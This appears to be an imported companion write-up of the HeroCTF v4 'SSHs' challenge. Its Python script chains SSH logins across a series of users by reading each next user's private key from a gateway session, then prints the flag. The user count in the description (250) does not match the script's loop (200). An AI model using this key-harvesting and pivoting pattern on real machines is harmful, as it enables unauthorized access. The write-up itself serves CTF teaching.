# SSHs

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E12593E6BA4034B9`
> Repository: HeroCTF/HeroCTF_v4
> Original path: Prog/SSHs/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Prog/SSHs/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** HeroCTF V 4
**Difficulty:** 

## Description

Every user can read the private rsa key of the next user. You just have to grab it, and ssh as the next. But... there are 250 ?!? Let's automate it ! (The last user has a *flag.txt* at the root of his home directory) The base credentials are: Format : <REDACTED_FLAG> Author : Log_s

## Concept

Every user can read the private rsa key of the next user. You just have to grab it, and ssh as the next. But... there are 250 ?!? Let's automate it ! (The last user has a *flag.txt* at the root of his home directory) The base credentials are: Format : <REDACTED_FLAG> Author : Log_s

## Objective

Reproduce the documented solution for SSHs and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up

## Tools

python, pwntools, file

## Phases

### analysis: Write up

This script solves the challenge. One mistake to not make here, is to chain the SSH sessions all together. The result would be a very slow response time (I mean VERY slow). So you'll notice every remote ssh connection is made from the gateway session (user1) that is available from the outside. For a simple ssh connections, I recommend using pwntools, that offers a few very usefull services. But it sadly doesn't allow chaining ssh sessions (for pivoting for exemple). You'll have to use other libr

```python
from jumpssh import SSHSession
from os import remove

host = '127.0.0.1'
port = 22

#Connect to machine
print("[*] Connect to gateway ssh account\n")
gateway = SSHSession(host, "user1", port=22, password=<REDACTED_SECRET>")

# Keep track of sessions
active_session = gateway
for i in range(2, 201):
    # Read Key
    key = active_session.get_cmd_output("./getSSHKey") # 4096 -> key size ; 36*2 -> header+footer size

    # Write Key
    open("key.tmp", "w").write(key)

    # Get next session and save it
    active_session.close()
    active_session = gateway.get_remote_session("127.0.0.1", username=f"user{i}", private_key_file="key.tmp")

    if i%50==0:
        print(f"[*] User {i}/200")

# Remove temporary file
remove("key.tmp")

# Read and print flag
print("\n[+] Flag : ", active_session.get_cmd_output("cat flag.txt"))
active_session.close()
```

## Source

- Repository: `HeroCTF/HeroCTF_v4`
- Path: `Prog/SSHs/README.md`
- Commit: `33057ed37e9c119c4ac9f949c9c14c451e46af4c`
- URL: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Prog/SSHs/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
